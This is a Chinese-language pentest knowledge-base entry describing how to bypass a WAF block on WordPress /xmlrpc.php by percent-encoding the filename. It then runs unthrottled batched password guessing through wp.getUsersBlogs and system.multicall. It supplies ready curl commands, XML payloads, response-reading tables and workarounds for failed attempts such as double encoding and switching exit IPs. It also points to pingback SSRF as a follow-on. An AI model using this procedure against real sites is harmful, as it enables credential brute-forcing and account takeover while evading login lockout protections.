# WordPress XML-RPC：字面 /xmlrpc.php 被 403 时用文件名百分号编码绕过 → 无限速批量口令校验

## 0. 前置条件（缺一不可）

1. 目标是 WordPress（`/wp-login.php`、`/?author=1`、`/wp-json/` 任一特征成立）。
2. `/xmlrpc.php` 字面访问被拦截，且拦截是**访问层**（LiteSpeed「Request forbidden by administrative rules」、nginx/WAF 返回 403/406 HTML 页），不是 WordPress 侧关掉 XML-RPC。判别：403 的 body 是 Web 服务器/WAF 文案、不含 WP 输出，基本就是访问层规则。
3. 前置若有 JS 挑战（本族 LiteSpeed 站点常见 `hc_js_gate`），手动带 `Cookie: hc_js_gate=1` 即可，不必真跑 JS。

## 1. 对照：确认字面路径被拦

```bash
H=https://<BLOG_HOST>
curl -sS -o /dev/null -w '%{http_code}\n' "$H/xmlrpc.php"
# 期望：403
curl -sS "$H/xmlrpc.php" | head -c 200
# 期望（LiteSpeed）：<html><body><h1>403 Forbidden</h1>Request forbidden by administrative rules.</body></html>
```

## 2. 编码绕过：让规则不命中、PHP 正常解码

WAF 规则按字面 `/xmlrpc.php` 匹配；把文件名里的字符编码成 `%XX`，Web 服务器解码后再交给 PHP-FPM，规则不命中即放行。

```bash
# 变体 A：点号编码
curl -sS -i --path-as-is -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  "$H/xmlrpc%2ephp"

# 变体 B：编码 r
curl -sS -i --path-as-is -H 'Content-Type: text/xml' --data-binary @list.xml "$H/xml%72pc.php"

# 变体 C（不同 WAF 实现）：大小写 + 编码组合 / 尾斜杠
#   /XMLRPC.php  /xmlrpc.php/  /xmlrpc%2Ephp  /xmlrpc.php%3f?x=1
```

`list.xml`：

```xml
<?xml version="1.0"?>
<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
```

**判据**：HTTP 200 且响应 `<methodResponse>` 里出现 `<string>system.multicall</string>`、`<string>wp.getUsersBlogs</string>`、`<string>pingback.ping</string>` —— 本靶标共 80 个方法。拿到这个列表就等于确认 XML-RPC 功能完全开放，403 只是路径规则。

> 注意：`curl` 加 `--path-as-is`，避免客户端/代理规范化 `%2e`；有系统代理时加 `--noproxy '*'` 直连。

## 3. 校准：匿名校验任意账号口令

```xml
<?xml version="1.0"?>
<methodCall><methodName>wp.getUsersBlogs</methodName><params>
  <param><value><string><USER></string></value></param>
  <param><value><string><PASSWORD></string></value></param>
</params></methodCall>
```

```bash
curl -sS -H 'Content-Type: text/xml' --data-binary @wl.xml "$H/xmlrpc%2ephp"
```

响应判读（先故意用错口令校准一次，别猜）：

| 响应 | 含义 |
|---|---|
| `<name>blogName</name>` + `<string>url</string>` | 口令正确，凭据有效 |
| `<faultCode><int>403</int>` + `Incorrect username or password.` | 认证逻辑执行了，口令/账号错 |
| `faultCode 403` 但文案为 `Bad login name or password` 等变体 | 同类，均为认证失败 |
| 429 / HTML 403 页 / 空响应 | 编码没生效或打到别的层，回第 2 步换变体 |

**用户名预言机**：`wp.getUsersBlogs` 对不存在用户与错口令都返回同一文案，所以它本身不区分；区分靠 `/wp-login.php` 的差异化文案与 `/?author=N` 作者归档（见 kb `wordpress-author-archive-wplogin-dual-channel-username-enum`）。拿到真实用户名后只用它跑口令，避免无效尝试。

## 4. 无限速证据 + 批量

```bash
# 单发 10 连（间隔 1s）：全部应为 200 + faultCode 403，无 429、无锁定文案
for i in $(seq 1 10); do
  curl -sS -o /dev/null -w '%{http_code}\n' -H 'Content-Type: text/xml' --data-binary @wl_bad.xml "$H/xmlrpc%2ephp"
  sleep 1
done
```

`system.multicall` 把 N 次认证压进一个请求：

```xml
<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
  <value><struct>
    <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
    <member><name>params</name><value><array><data><value><array><data>
      <value><string><USER></string></value><value><string><PW1></string></value>
    </data></array></value></data></array></value></member>
  </struct></value>
  <!-- 重复 struct，每段一组 <USER>/<PWn> -->
</data></array></value></param></params></methodCall>
```

单请求 3 组实测返回 3 条 fault 结果，说明批量通道成立。**批量脚本直接用 kb `wordpress-xml-rpc-system.multicall-批量口令爆破-含判定特征校准`（id 177）**：把 `BASE + "/xmlrpc.php"` 改成 `BASE + "/xmlrpc%2ephp"`，判据 `blogName` 不变，BATCH 取 10~50（过大触发 PHP post_max_size / max_input_vars 时改批次）。频率上保守些（每批间隔 2s），这是速度与大体积请求被后端丢弃之间的取舍。

## 5. 限速旁路的定性证据（写报告用）

同一主机上做对照，证明「有防护但被旁路」：

```bash
# wp-login 连续错误 → 第 7 次 429（本靶标 117B 响应体）
for i in $(seq 1 10); do
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
    -H 'Cookie: hc_js_gate=1' -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'log=<USER>&pwd=wrong&wp-submit=Log+In&testcookie=1' "$H/wp-login.php"
done
```

结论链：wp-login 有窗口限速（429）→ 编码后的 xmlrpc 通道 10 连发无 429 → 该通道不受登录锁定策略约束，构成在线系数暴力校验的旁路。

## 6. 失败时的常见原因

- **编码变体被同时拦**：Web 服务器先把 `%2e` 规范化为 `.` 再匹配规则。换 `%72`、双重编码 `%252e`、或大小写/尾斜杠组合逐个试；仍不行说明规则本身会解码，此路不通（记为 negative）。
- **返回 200 但是 WordPress「XML-RPC services are disabled」**：`xmlrpc_enabled` 过滤器真关了功能，编码也无用。
- **返回 405 Method Not Allowed**：只允许 POST，确认用的是 POST + `Content-Type: text/xml`。
- **multicall 里部分子调用返回 faultCode 400/其他**：批次里面有格式问题（XML 转义：口令含 `& < >` 必须实体化），或单请求过大被 PHP 截断，减 BATCH。
- **偶发 429**：站点在 xmlrpc 前面也挂了 rate limit（少见），退回单发 + 随机间隔，或换出口。
- **口令含特殊字符**：一律 XML 实体转义（`&amp;` `&lt;` `&gt;` `&quot;` `&apos;`），否则整包解析失败，看起来像“全部认证失败”。

## 7. 边界与后续面

- 入口打通后，除口令校验还可继续做：`pingback.ping` 盲 SSRF（OOB 回连验证）、`system.multicall` 内混入其他方法做单请求多探测、`wp.getUsersBlogs` 成功响应里的 `blogName`/`url` 作为口令正确的确认字段。
- 本条只解决**访问层绕过 + 通道无限速的判定**；真正的字典与并发策略复用 id 177，绕过登录锁定的对照手法见 id 918（`wp.getUsersBlogs` 绕过自研登录锁定），三者分工为：本条打通入口 → 177 跑批量 → 918 处理有锁定插件的情况。